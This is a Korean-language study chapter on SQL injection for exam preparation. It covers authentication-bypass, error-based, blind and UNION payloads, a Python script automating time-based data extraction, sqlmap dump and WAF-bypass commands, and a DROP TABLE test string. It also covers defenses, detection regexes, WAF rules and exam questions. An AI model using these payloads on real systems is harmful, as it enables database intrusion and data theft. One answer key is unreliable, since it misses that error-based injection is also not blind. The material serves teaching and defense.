# 02. SQL Injection 공격 및 방어

## 📋 개요

SQL Injection은 웹 애플리케이션의 입력값을 통해 SQL 쿼리를 조작하여 데이터베이스를 공격하는 기법입니다. Normal, Error-based, Blind, Time-based 등 다양한 유형이 있으며, Prepared Statement를 통해 방어할 수 있습니다.

## 📚 상세 내용

### 1. SQL Injection 유형

```mermaid
graph TB
    SQLi[SQL Injection 유형]
    
    SQLi --> Classic[Classic SQLi<br/>일반적인 인젝션]
    SQLi --> Error[Error-based SQLi<br/>에러 메시지 이용]
    SQLi --> Blind[Blind SQLi<br/>Boolean/Time-based]
    SQLi --> Union[Union-based SQLi<br/>UNION 쿼리 이용]
    
    Blind --> Boolean[Boolean Blind<br/>참/거짓 응답]
    Blind --> Time[Time-based Blind<br/>시간 지연 이용]
    
    style Classic fill:#ffcdd2
    style Error fill:#f8bbd0
    style Blind fill:#e1bee7
    style Union fill:#d1c4e9
```

### 2. Classic SQL Injection

**취약한 코드**:
```php
<?php
// 취약한 코드
$username = $_POST['username'];
$password = $_POST['password'];

$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";
$result = mysqli_query($conn, $query);

if(mysqli_num_rows($result) > 0) {
    echo "Login successful";
}
?>
```

**공격 페이로드**:
```sql
-- 인증 우회
Username: admin' OR '1'='1' --
Password: anything

-- 실행되는 쿼리
SELECT * FROM users WHERE username='admin' OR '1'='1' --' AND password='anything'

-- 모든 사용자 조회
Username: ' OR 1=1 --
Password: 

-- 실행되는 쿼리
SELECT * FROM users WHERE username='' OR 1=1 --' AND password=''
```

**공격 프로세스**:
```mermaid
sequenceDiagram
    participant A as 공격자
    participant W as 웹 앱
    participant D as 데이터베이스
    
    A->>W: username: admin' OR '1'='1' --
    W->>D: SELECT * FROM users<br/>WHERE username='admin'<br/>OR '1'='1' --'
    D->>W: 모든 사용자 반환
    W->>A: 로그인 성공
    
    Note over A,D: 인증 우회 성공
```

### 3. Error-based SQL Injection

**에러 메시지를 통한 정보 수집**:
```sql
-- 데이터베이스 버전 확인
' AND 1=CONVERT(int, @@version) --

-- 테이블 이름 추출
' AND 1=CONVERT(int, (SELECT TOP 1 name FROM sysobjects WHERE xtype='U')) --

-- 컬럼 이름 추출
' AND 1=CONVERT(int, (SELECT TOP 1 column_name FROM information_schema.columns WHERE table_name='users')) --
```

### 4. Blind SQL Injection

**Boolean-based Blind SQLi**:
```sql
-- 데이터베이스 이름 길이 확인
' AND LENGTH(DATABASE())=8 --

-- 데이터베이스 이름 첫 글자 확인
' AND SUBSTRING(DATABASE(),1,1)='a' --

-- 사용자 존재 여부 확인
' AND (SELECT COUNT(*) FROM users WHERE username='admin')=1 --
```

**Time-based Blind SQLi**:
```sql
-- MySQL
' AND IF(1=1, SLEEP(5), 0) --

-- PostgreSQL
' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE 0 END) --

-- MS SQL
' AND IF(1=1) WAITFOR DELAY '00:00:05' --

-- 데이터 추출
' AND IF(SUBSTRING(DATABASE(),1,1)='a', SLEEP(5), 0) --
```

**Blind SQLi 자동화**:
```python
import requests
import string
import time

url = "http://example.com/login"
database_name = ""

# 데이터베이스 이름 추출
for position in range(1, 20):
    for char in string.ascii_lowercase + string.digits:
        payload = f"admin' AND SUBSTRING(DATABASE(),{position},1)='{char}' AND SLEEP(3)--"
        
        start_time = time.time()
        response = requests.post(url, data={'username': payload, 'password': 'test'})
        elapsed_time = time.time() - start_time
        
        if elapsed_time >= 3:
            database_name += char
            print(f"Found: {database_name}")
            break
    else:
        break

print(f"Database name: {database_name}")
```

### 5. Union-based SQL Injection

**UNION 쿼리 이용**:
```sql
-- 컬럼 수 확인
' ORDER BY 1 --
' ORDER BY 2 --
' ORDER BY 3 --  (에러 발생 시 컬럼 수는 2개)

-- UNION으로 데이터 추출
' UNION SELECT NULL, NULL --
' UNION SELECT username, password FROM users --
' UNION SELECT table_name, NULL FROM information_schema.tables --

-- 여러 데이터 결합
' UNION SELECT CONCAT(username,':',password), NULL FROM users --
```

### 6. 방어 기법

**Prepared Statement (가장 효과적)**:
```java
// Java - PreparedStatement
String query = "SELECT * FROM users WHERE username = ? AND password = ?";
PreparedStatement pstmt = conn.prepareStatement(query);
pstmt.setString(1, username);
pstmt.setString(2, password);
ResultSet rs = pstmt.executeQuery();
```

```python
# Python - Parameterized Query
import mysql.connector

cursor = conn.cursor(prepared=True)
query = "SELECT * FROM users WHERE username = %s AND password = %s"
cursor.execute(query, (username, password))
result = cursor.fetchall()
```

```php
// PHP - PDO Prepared Statement
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = :username AND password = :password");
$stmt->bindParam(':username', $username);
$stmt->bindParam(':password', $password);
$stmt->execute();
$result = $stmt->fetchAll();
```

**ORM 사용**:
```python
# Django ORM
from django.contrib.auth.models import User

# 안전 - ORM이 자동으로 이스케이프
user = User.objects.filter(username=username, password=password).first()

# 위험 - raw SQL
user = User.objects.raw("SELECT * FROM users WHERE username='%s'" % username)
```

**입력 검증**:
```python
import re

def validate_input(user_input):
    # 화이트리스트 방식
    if not re.match(r'^[a-zA-Z0-9_]+$', user_input):
        raise ValueError("Invalid input")
    
    # 길이 제한
    if len(user_input) > 50:
        raise ValueError("Input too long")
    
    # SQL 키워드 차단 (보조적 방법)
    dangerous_keywords = ['SELECT', 'UNION', 'DROP', 'INSERT', 'UPDATE', 'DELETE', '--', ';']
    for keyword in dangerous_keywords:
        if keyword.upper() in user_input.upper():
            raise ValueError("Dangerous keyword detected")
    
    return user_input
```

### 7. SQLMap 사용 (자동화 도구)

```bash
# 기본 스캔
sqlmap -u "http://example.com/page?id=1"

# POST 데이터 스캔
sqlmap -u "http://example.com/login" --data="username=admin&password=test"

# 쿠키 사용
sqlmap -u "http://example.com/page?id=1" --cookie="PHPSESSID=abc123"

# 데이터베이스 목록
sqlmap -u "http://example.com/page?id=1" --dbs

# 테이블 목록
sqlmap -u "http://example.com/page?id=1" -D database_name --tables

# 데이터 덤프
sqlmap -u "http://example.com/page?id=1" -D database_name -T users --dump

# WAF 우회
sqlmap -u "http://example.com/page?id=1" --tamper=space2comment
```

## 🔗 출처 및 참고자료

1. **OWASP 문서**:
   - [SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)

2. **도구**:
   - [SQLMap](https://sqlmap.org/)
   - [jSQL Injection](https://github.com/ron190/jsql-injection)

## 💡 핵심 과제

### 과제 1: Prepared Statement 변환
```php
// 취약한 코드를 안전한 코드로 변환
// Before
$query = "SELECT * FROM products WHERE category='$category' AND price < $price";

// After
$stmt = $pdo->prepare("SELECT * FROM products WHERE category = ? AND price < ?");
$stmt->execute([$category, $price]);
```

### 과제 2: SQLi 탐지 스크립트
```python
# SQL Injection 패턴 탐지
import re

def detect_sqli(user_input):
    sqli_patterns = [
        r"(\bOR\b|\bAND\b).*=.*",
        r"--",
        r";",
        r"\bUNION\b.*\bSELECT\b",
        r"'.*OR.*'.*=.*'",
        r"\bSLEEP\b\(",
        r"\bWAITFOR\b",
    ]
    
    for pattern in sqli_patterns:
        if re.search(pattern, user_input, re.IGNORECASE):
            return True, f"Detected pattern: {pattern}"
    
    return False, "Clean"

# 테스트
test_inputs = [
    "admin",
    "admin' OR '1'='1",
    "1; DROP TABLE users--",
    "' UNION SELECT NULL--"
]

for inp in test_inputs:
    detected, msg = detect_sqli(inp)
    print(f"{inp}: {msg}")
```

### 과제 3: WAF 룰 작성
```bash
# ModSecurity 룰
SecRule ARGS "@rx (\bor\b|\band\b).*(=|>|<)" \
    "id:1001,phase:2,deny,status:403,msg:'SQL Injection Attempt'"

SecRule ARGS "@rx union.*select" \
    "id:1002,phase:2,deny,status:403,msg:'UNION-based SQLi'"
```

## 📝 주요 기출문제

### 문제 1 (2024년 기출)
**문제**: SQL Injection 방지를 위한 Prepared Statement의 원리는?

1. SQL 쿼리와 데이터를 분리하여 처리
2. 입력값을 암호화
3. 데이터베이스 권한 제한
4. 방화벽 설정

**정답**: 1번

**해설**: Prepared Statement는 SQL 쿼리 구조와 데이터를 분리하여, 데이터가 SQL 명령어로 해석되지 않도록 합니다.

---

### 문제 2 (2023년 기출)
**문제**: Blind SQL Injection에서 사용하는 기법이 아닌 것은?

1. Boolean-based
2. Time-based
3. Error-based
4. UNION-based

**정답**: 4번

**해설**: UNION-based는 Blind SQLi가 아닌 일반적인 SQLi 기법입니다. Blind SQLi는 Boolean-based와 Time-based로 구분됩니다.

---

### 문제 3 (2022년 기출)
**문제**: 다음 중 SQL Injection 공격 페이로드는?

1. `<script>alert(1)</script>`
2. `admin' OR '1'='1' --`
3. `../../../etc/passwd`
4. `${7*7}`

**정답**: 2번

**해설**: `admin' OR '1'='1' --`는 전형적인 SQL Injection 페이로드로 인증을 우회합니다.

---

### 문제 4 (2024년 기출)
**문제**: Time-based Blind SQL Injection에서 사용하는 MySQL 함수는?

1. SLEEP()
2. WAIT()
3. DELAY()
4. PAUSE()

**정답**: 1번

**해설**: MySQL에서는 SLEEP() 함수를 사용하여 시간 지연을 발생시킵니다. MS SQL은 WAITFOR DELAY를 사용합니다.

---

### 문제 5 (2023년 기출)
**문제**: ORM(Object-Relational Mapping) 사용의 장점은?

1. 쿼리 성능 향상
2. SQL Injection 자동 방어
3. 데이터베이스 용량 감소
4. 네트워크 속도 향상

**정답**: 2번

**해설**: ORM은 SQL 쿼리를 자동으로 생성하고 파라미터를 안전하게 처리하여 SQL Injection을 방어합니다.

---

## 🎯 학습 체크리스트

- [ ] SQL Injection 유형별 차이점 이해
- [ ] Prepared Statement 사용법 숙달
- [ ] Blind SQLi 공격 원리 파악
- [ ] SQLMap 도구 사용법
- [ ] ORM 사용 방법
- [ ] 입력 검증 기법
- [ ] WAF 룰 작성
